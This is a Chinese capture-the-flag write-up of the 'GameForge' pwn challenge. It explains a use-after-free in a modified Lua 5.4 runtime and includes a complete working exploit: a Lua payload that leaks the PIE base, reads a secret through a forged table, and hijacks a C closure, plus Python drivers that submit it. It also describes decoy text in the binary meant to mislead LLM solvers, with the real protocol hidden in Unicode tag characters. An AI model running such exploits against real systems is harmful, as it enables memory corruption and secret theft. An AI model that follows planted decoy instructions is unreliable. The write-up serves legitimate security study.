# 10  GameForge（PWN 1000）

赛事：CCB 2026 · 10-GameForge
flag：flag{8STVZ5dZ1B7PUn41GMkT4U3hHjNm5aRV}
脚本：`solve_gameforge.py`
方式：在线（TinyFat 实例，域名在赛中轮换过一次）
环境：WSL2 Ubuntu-24.04 + Python 3.14.6 + gdb/pwndbg + 原版 gameforge-runner ELF

> 一句话：`world.checkpoint` 把压缩数组指针算出的绝对写地址存进快照，表扩容释放旧数组后 `world.compact` 成了 UAF 写；先改 44 字节长 TString 的 `u.lnglen` 读 OOB 泄露 PIE，再伪造 Table 的 `array` 指针读 `runtime_secret`，最后把真 CClosure 的 `f` 改成隐藏 channel 走 HMAC 协议。

题面。Live Ops 脚本控制台，运营脚本跑在沙箱 Lua 里，可以改玩家状态、发物品、广播事件。SDK 给 stripped static-pie ELF `gameforge-runner`。要从运行产物里拿 flag。

考点。修改版 Lua 5.4 的压缩数组布局加自定义 8 MiB bump/free-list 分配器；本质是延迟写快照保存了会失效的绝对地址，释放窗口构成 UAF 写，再用类型混淆和真 CClosure 过门禁。

思路。第一反应是 Lua 沙箱逃逸或模板注入，但 `load/loadfile/dofile` 和 `string.dump` 被删、无 debug/io/os 库，普通 Lua 代码够不到隐藏函数。真正的缝在自定义 `world.checkpoint`：它不保存表引用，而是在注册时按 `t->array` 算出 `destA=t->array-8*slot` 和 `destB=t->array+slot+3` 存进静态链表，`world.compact` 再按绝对地址写回。表数组一旦被 resize 或回收，旧块进 free list 被别的对象复用，compact 就把 8 字节 value 和 1 字节类型 3 写到新对象上。

反转：原以为可见 ASCII 的 report 契约是真的，实际是 LLM 诱饵。真协议只编码在文件偏移 `0xe61c0` 的 U+E0000–U+E007F tag 字符里，逐字节减 0xE0000 解码得 `gameforge-sync/1`。

检索链：`strings` 只看到可见 ASCII 诱饵，按 `0xE0000` 段 UTF-8 首字节 `F3 A0` 扫描 `gameforge-runner` 的 `.rodata` 得 1 段 1426 字符，逐字节减 `0xE0000` 解码出 `PROFILE-BEGIN ... PROFILE-END`。

关键步骤。先排空 0x50/0x70 free bin，建 alimit=8 的 T 与相邻空表 U → `checkpoint(T,6,0x20000)` 记下 `T.array+0x10` 的写地址 → `T[9]=9` 触发 resize 释放旧数组，`string.rep("R",44)` 同桶复用该块 → `compact()` 改长 TString 的 `u.lnglen`，OOB 读 0x20000 字节，在偏移 0x68 取 U.node 的 dummynode 指针 PIE+0xe9af0 → 算 PIE base → `print("AAAAA\3\3")` 在输出缓冲区偏移 5、6 种 0x03 tag → 新建 alimit=4 的 T2，`checkpoint(T2,3,header)` 与 `checkpoint(T2,2,pie+0x146218)`，`T2[5]=5` 释放数组块，`V={}` 的 Table 对象复用该块，`compact()` 改 V 的 header 和 array 指针 → `V[11]` 读 PIE+0x1461c0、`V[10]` 读 PIE+0x1461c8 得 16 字节 `runtime_secret` → 再建 T3，`checkpoint(T3,1,pie+0xc8f0)` 指向 `CClosure->f`，`T3[5]=5` 后 `coroutine.wrap(function() end)` 的真 1-upvalue CClosure 复用该块，`compact()` 把 f 改成隐藏 channel → 纯 Lua SHA-256/HMAC 发 hello/auth/report，H3 返回 flag。

结论。U.node 的 dummynode 指针减 `0xe9af0` 得 PIE base，`runtime_secret` 位于 PIE+`0x1461c0` 共 16 字节，隐藏 channel 位于 PIE+`0xc8f0`；协议会话 session=`6e985b728e4e9e0f03bcd60032f28281`，token=`7eb2456ef2e1e5d00e4b02d252fd1f849a977cf2e675bb501b51a29f7b5abe44`，H3 返回 `flag{8STVZ5dZ1B7PUn41GMkT4U3hHjNm5aRV}`；平台回执 `is_pass=true, score=909.46, is_duplicate=false`。 障碍1：Lua 沙箱删了 `load/loadfile/dofile/string.dump` 且无 debug/io/os → 绕法：不逃逸 Lua，只打 C 绑定 `world.checkpoint/compact` 的延迟写快照 障碍2：隐藏 channel 0xc8f0 无任何 xref，入口门禁要求当前 func 的 TValue tag 为 0x66 且 CClosure 在 GC 链表里 → 绕法：不伪造堆上闭包，覆写 `coroutine.wrap` 返回的真 CClosure 的 f 字段 障碍3：短字符串 shrlen 写 0xff 被 VM 的 `movsx` 当负数 clamp 成 0，`#s` 返回 0 → 绕法：改用 44 字节长 TString 的 `u.lnglen`，既匹配 0x70 分配桶又不碰 header/marked/hash 障碍4：dummynode 指针低 12 位是 0xaf0，堆里也有低 12 位 0xaf0 的普通指针，ASLR 开启时按候选计数会选错 PIE base → 绕法：停 GC 后分配 128 个空表与 128 个 44 字节长字符串排空 0x50/0x70 bin，让 U 紧邻 P，固定 offset 0x68 取真 dummynode

关键输出：

```text
H1={"ok":true,"session":"6e985b728e4e9e0f03bcd60032f28281","server_nonce":"6f926110ce97b60dc14bb75a64b0d8ad"}
H2={"ok":true,"token":"7eb2456ef2e1e5d00e4b02d252fd1f849a977cf2e675bb501b51a29f7b5abe44"}
H3={"ok":true,"flag":"flag{8STVZ5dZ1B7PUn41GMkT4U3hHjNm5aRV}"}
POST /api/v1/scripts -> 201
POST /api/v1/scripts/33b672a588844b9989153fdcc9b928ba/run -> 200
HTTP 200
{"code":"AD-000000","message":"","detail":"","timestamp":1798329426.114161,"data":{"is_pass":true,"score":909.46,"is_duplicate":false}}
profile 测试向量 HMAC-SHA256(key=000102...0f, msg=ascii(client_nonce||server_nonce||session))[0:16] = ac3240c771769498a721dc59b484fc19
```

踩过的坑：

| 现象 | 原因 | 改法 |
|---|---|---|
| 可见 ASCII 的 gameforge-report/1 和“不要解码非打印 profile”像是官方说明 | 实际是 LLM 诱饵文本，真正协议只在 U+E0000 tag 字符里 | 忽略提示，扫描 F3 A0 开头四字节 UTF-8 解码得到 gameforge-sync/1 |
| 短字符串 shrlen 改成 0xff 后 #s 返回 0 | VM 用 movsx 按有符号字节读 shrlen 并 cmovs 清零 | 改成长字符串只写 u.lnglen，保留 header 与 marked |
| ASLR 开启时按“低 12 位 0xaf0”候选计数选 PIE base，读 secret 得到 nil | 堆内也有同低位的普通指针，free bin 里的旧块邻居不可控 | 停 GC 并排空 0x50/0x70 bin，让 U 紧跟 P，固定读偏移 0x68 |
| 旧实例域名 web-bb4a6ed145 约 30 分钟后返回 TinyFat 404 | 靶场域名轮换 | 重新查 dynamic API 拿新域名 web-40cce633df，同一脚本直接出 flag |
| alimit=4 数组块 total=0x50，alimit=8 是 0x70，初始以为都按 9*alimit+4 | 解码 free 公式发现仅 alimit∈{4,8,11} 用 9*alimit+4，其余是 25*alimit+0x104 | 选 0x50 对 1-upvalue CClosure，0x70 对 44 字节长 TString |

原理回溯。根因是 checkpoint 快照保存的是 `t->array` 派生出的绝对地址而非表引用，触发条件是注册后让表数组释放并经 free list 被另一类型对象复用。利用链是 UAF 8 字节写加 1 字节 tag 写：第一段把长 TString 的 lnglen 撑大得到 OOB 读并泄 PIE，第二段把空 Table 改成 alimit=0x10000、array 指向 PIE 数据区，借输出缓冲区里种的 0x03 tag 当合法整数标签读 secret，第三段改真 CClosure 的 f 落进未导出的 channel。防御视角是快照改存表引用加 slot 并在 compact 时重算地址，或者对已释放的数组块做 epoch/代数校验，channel 也不该只靠 CClosure 类型检查当权限。

锚点：攻击类别为 UAF 延迟写（write-after-free）加类型混淆，无公开 CVE；目标是自己改过压缩数组实现的 Lua 5.4 运行时。

复盘。卡了三处。第一处是把可见 ASCII 的 report 契约和“别解码”警告当真，绕到 tag 字符才拿到真 profile。第二处是 `#s` 一直为 0，gdb 硬件读 watchpoint 追到 PIE+0x218bd 的 `movsx rax, byte [rax+0xb]` 加 `cmovs rax, 0`，才知 shrlen 按有符号字节解释。第三处是非 gdb 的 ASLR 进程里候选计数选中了堆指针当 PIE base，读 secret 全是 nil，改排空 free bin 做确定性相邻布局后才稳。查的是分配器 0x26670 的 free list 分桶和 Table 压缩数组读写函数 0x1de90/0x1e760，沉淀：看到“延迟写绝对地址”先构造对象复用，别急着找传统栈溢出；类型长度字段被改后行为不对，直接硬件 watchpoint 看汇编比猜结构快。

![图 10-1  GameForge 出旗页](images/10-1-出旗页.png)

## 关键脚本

### `solve_gameforge.py`

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""GameForge (CCB2026-10L) remote exploit driver.

Usage:
    python solve_gameforge.py http://web-40cce633df.ccb.xctf.org.cn

What it does:
    1. POST /api/v1/scripts        -> store the Lua exploit as a live-ops pulse
    2. POST /api/v1/scripts/{id}/run -> server-side gameforge-runner executes it
    3. Print run.output (H1/H2/H3 protocol responses, H3 contains the flag)

The complete Lua exploit is embedded below so this single file is self-contained.
"""
import sys, time, requests

LUA_EXPLOIT = r"""-- GameForge Live Ops exploit: checkpoint stale-write -> PIE leak -> secret read -> CClosure hijack -> hidden runtime channel
local function rrot(x,n) return ((x >> n) | (x << (32-n))) & 0xffffffff end
local K = {
0x428a2f98,0x71374491,0xb5c0fbcf,0xe9b5dba5,0x3956c25b,0x59f111f1,0x923f82a4,0xab1c5ed5,
0xd807aa98,0x12835b01,0x243185be,0x550c7dc3,0x72be5d74,0x80deb1fe,0x9bdc06a7,0xc19bf174,
0xe49b69c1,0xefbe4786,0x0fc19dc6,0x240ca1cc,0x2de92c6f,0x4a7484aa,0x5cb0a9dc,0x76f988da,
0x983e5152,0xa831c66d,0xb00327c8,0xbf597fc7,0xc6e00bf3,0xd5a79147,0x06ca6351,0x14292967,
0x27b70a85,0x2e1b2138,0x4d2c6dfc,0x53380d13,0x650a7354,0x766a0abb,0x81c2c92e,0x92722c85,
0xa2bfe8a1,0xa81a664b,0xc24b8b70,0xc76c51a3,0xd192e819,0xd6990624,0xf40e3585,0x106aa070,
0x19a4c116,0x1e376c08,0x2748774c,0x34b0bcb5,0x391c0cb3,0x4ed8aa4a,0x5b9cca4f,0x682e6ff3,
0x748f82ee,0x78a5636f,0x84c87814,0x8cc70208,0x90befffa,0xa4506ceb,0xbef9a3f7,0xc67178f2}
local function sha256(msg)
  local h0,h1,h2,h3,h4,h5,h6,h7 = 0x6a09e667,0xbb67ae85,0x3c6ef372,0xa54ff53a,0x510e527f,0x9b05688c,0x1f83d9ab,0x5be0cd19
  local len = #msg
  msg = msg .. "\128" .. string.rep("\0", (55 - len) % 64) .. string.pack(">I8", len * 8)
  for pos = 1, #msg, 64 do
    local w = {}
    for i = 0, 15 do w[i] = string.unpack(">I4", msg, pos + i*4) end
    for i = 16, 63 do
      local s0 = rrot(w[i-15],7) ~ rrot(w[i-15],18) ~ (w[i-15] >> 3)
      local s1 = rrot(w[i-2],17) ~ rrot(w[i-2],19) ~ (w[i-2] >> 10)
      w[i] = (w[i-16] + s0 + w[i-7] + s1) & 0xffffffff
    end
    local a,b,c,d,e,f,g,hh = h0,h1,h2,h3,h4,h5,h6,h7
    for i = 0, 63 do
      local S1 = rrot(e,6) ~ rrot(e,11) ~ rrot(e,25)
      local ch = (e & f) ~ ((~e) & g)
      local t1 = (hh + S1 + ch + K[i+1] + w[i]) & 0xffffffff
      local S0 = rrot(a,2) ~ rrot(a,13) ~ rrot(a,22)
      local maj = (a & b) ~ (a & c) ~ (b & c)
      local t2 = (S0 + maj) & 0xffffffff
      hh = g; g = f; f = e; e = (d + t1) & 0xffffffff
      d = c; c = b; b = a; a = (t1 + t2) & 0xffffffff
    end
    h0=(h0+a)&0xffffffff; h1=(h1+b)&0xffffffff; h2=(h2+c)&0xffffffff; h3=(h3+d)&0xffffffff
    h4=(h4+e)&0xffffffff; h5=(h5+f)&0xffffffff; h6=(h6+g)&0xffffffff; h7=(h7+hh)&0xffffffff
  end
  return string.pack(">I4I4I4I4I4I4I4I4",h0,h1,h2,h3,h4,h5,h6,h7)
end
local function hmac(key, msg)
  if #key > 64 then key = sha256(key) end
  key = key .. string.rep("\0", 64 - #key)
  local ip, op = {}, {}
  for i = 1, 64 do
    local b = key:byte(i)
    ip[i] = string.char(b ~ 0x36)
    op[i] = string.char(b ~ 0x5c)
  end
  return sha256(table.concat(op) .. sha256(table.concat(ip) .. msg))
end
local function tohex(s) return (s:gsub(".", function(c) return string.format("%02x", c:byte()) end)) end
local function jget(s,k) return s:match('"' .. k .. '"%s*:%s*"([^"]*)"') end
local function jok(s) return s:match('"ok"%s*:%s*true') ~= nil end

-- Phase 1: drain free lists, place U (Table with dummynode PIE ptr) right after T's array,
-- then stale-write its reallocated chunk as a long TString and OOB-read U.node.
collectgarbage("stop")
for i=1,128 do local x={} end
for i=1,128 do local z=string.rep("X",44) end
local T={1,2,3,4,5,6,7,8}
local U={}
world.checkpoint(T,6,0x20000)
T[9]=9
local s=string.rep("R",44)
world.compact()
local pie=nil
for off=0,0x1fff8,8 do
  local v=string.unpack("<I8", s, off+1)
  if v>0x100000000 and v<0x800000000000 and (v & 0xfff)==0xaf0 then
    local cand=v-0xe9af0
    if (cand & 0xfff)==0 and cand>0x400000 then pie=cand; break end
  end
end
if not pie then print("LEAKFAIL"); return end

-- Plant tag bytes 0x03 at output-buffer offsets 5 and 6 for the two reads below
print("AAAAA\3\3")

-- Phase 2: corrupt an empty Table object into arbitrary-array-read over PIE .bss
local S = pie + 0x1461c0        -- runtime_secret address
local idx = 11
local X = S + 8*idx             -- array pointer to feed corrupted Table
local hdr = 0x00010000007f0805  -- tt=5,marked=8,flags=0x7f,lsizenode=0,alimit=0x10000
local T2={1,2,3,4}
world.checkpoint(T2,3,hdr)
world.checkpoint(T2,2,X)
T2[5]=5
local V={}
world.compact()
local lo=V[idx]                 -- reads 8 bytes @ S (tag byte at output buffer offset 6)
local hi=V[idx-1]               -- reads 8 bytes @ S+8 (tag byte at output buffer offset 5)
local secret=string.pack("<I8I8", lo, hi)

-- Phase 3: stale-write into a genuine 1-upvalue CClosure -> f = hidden runtime channel
local T3={1,2,3,4}
world.checkpoint(T3,1,pie+0xc8f0)
T3[5]=5
local co=coroutine.create(function() end)
local w=coroutine.wrap(function() end)
world.compact()

-- Protocol gameforge-sync/1
local client_nonce=tohex(secret):sub(1,32)
local hello='{"proto":"gameforge-sync","v":1,"op":"hello","seq":1,"client_nonce":"'..client_nonce..'"}'
local r1=w(hello)
print("H1="..tostring(r1))

local session=jget(r1,"session")
local server_nonce=jget(r1,"server_nonce")
if not session or not server_nonce then print("HELLO_FAIL"); return end

local proof=tohex(hmac(secret, client_nonce..server_nonce..session):sub(1,16))
local skey=hmac(secret, "session"..client_nonce..server_nonce..session):sub(1,16)
local auth_can="auth|gameforge-sync|1|2|"..session.."|"..proof
local mac=tohex(hmac(skey, auth_can):sub(1,16))
local auth='{"proto":"gameforge-sync","v":1,"op":"auth","seq":2,"session":"'..session..'","proof":"'..proof..'","mac":"'..mac..'"}'
local r2=w(auth)
print("H2="..tostring(r2))

local token=jget(r2,"token")
if not token then print("AUTH_FAIL"); return end

local rep_can="report|gameforge-sync|1|3|"..session.."|"..token
local mac2=tohex(hmac(skey, rep_can):sub(1,16))
local report='{"proto":"gameforge-sync","v":1,"op":"report","seq":3,"session":"'..session..'","token":"'..token..'","mac":"'..mac2..'"}'
local r3=w(report)
print("H3="..tostring(r3))
"""


def main():
    if len(sys.argv) < 2:
        print("usage: python solve_gameforge.py <base_url>")
        raise SystemExit(2)
    base = sys.argv[1].rstrip('/')
    s = requests.Session()
    name = "pulse-%x" % int((time.time() * 1000) % 0xffffffff)
    r = s.post(base + "/api/v1/scripts", json={"name": name, "source": LUA_EXPLOIT}, timeout=20)
    print("POST /api/v1/scripts ->", r.status_code)
    r.raise_for_status()
    sid = r.json()["script"]["id"]
    t0 = time.time()
    r = s.post(base + "/api/v1/scripts/%s/run" % sid, json={}, timeout=40)
    print("POST /api/v1/scripts/%s/run -> %d (%.2fs)" % (sid, r.status_code, time.time() - t0))
    r.raise_for_status()
    j = r.json()
    out = (j.get("run") or {}).get("output")
    print(out)
    for line in (out or "").splitlines():
        if line.startswith("H3="):
            print(line)


if __name__ == "__main__":
    main()
```

### `run_remote.py`

```python
import sys, os, json, time, re, requests
base = sys.argv[1].rstrip('/')
lua_path = sys.argv[2] if len(sys.argv)>2 else os.path.join(os.path.dirname(__file__),'solve_gameforge.lua')
src = open(lua_path,'rb').read().decode('utf-8')
s = requests.Session()
name = "pulse-%x" % int(time.time()*1000 % 0xffffffff)
r = s.post(base+"/api/v1/scripts", json={"name":name,"source":src}, timeout=20)
print("POST", r.status_code, r.text[:300])
if r.status_code not in (200,201):
    sys.exit(1)
sid = r.json()["script"]["id"]
t0=time.time()
r = s.post(base+f"/api/v1/scripts/{sid}/run", json={}, timeout=40)
print("RUN", r.status_code, "elapsed", round(time.time()-t0,2), "len", len(r.text))
print("RAW", r.text[:3000])
try:
    j=r.json()
    out = j.get("run",{}).get("output")
    if out is None: out = j.get("output")
    print("OUTPUT_REPR", repr(out))
    for line in (out or "").splitlines():
        if any(k in line for k in ("H1=","H2=","H3=","flag","FLAG","E_AUTH","E_REQUEST","LEAKFAIL","FAIL")):
            print("LINE", line)
except Exception as e:
    print("json err", e)
```

### 命令清单

```powershell
python solve_gameforge.py http://web-40cce633df.ccb.xctf.org.cn
python run_remote.py http://web-40cce633df.ccb.xctf.org.cn solve_gameforge.lua
```

### 依赖

- python 3.14（本机 3.14.6）
- requests
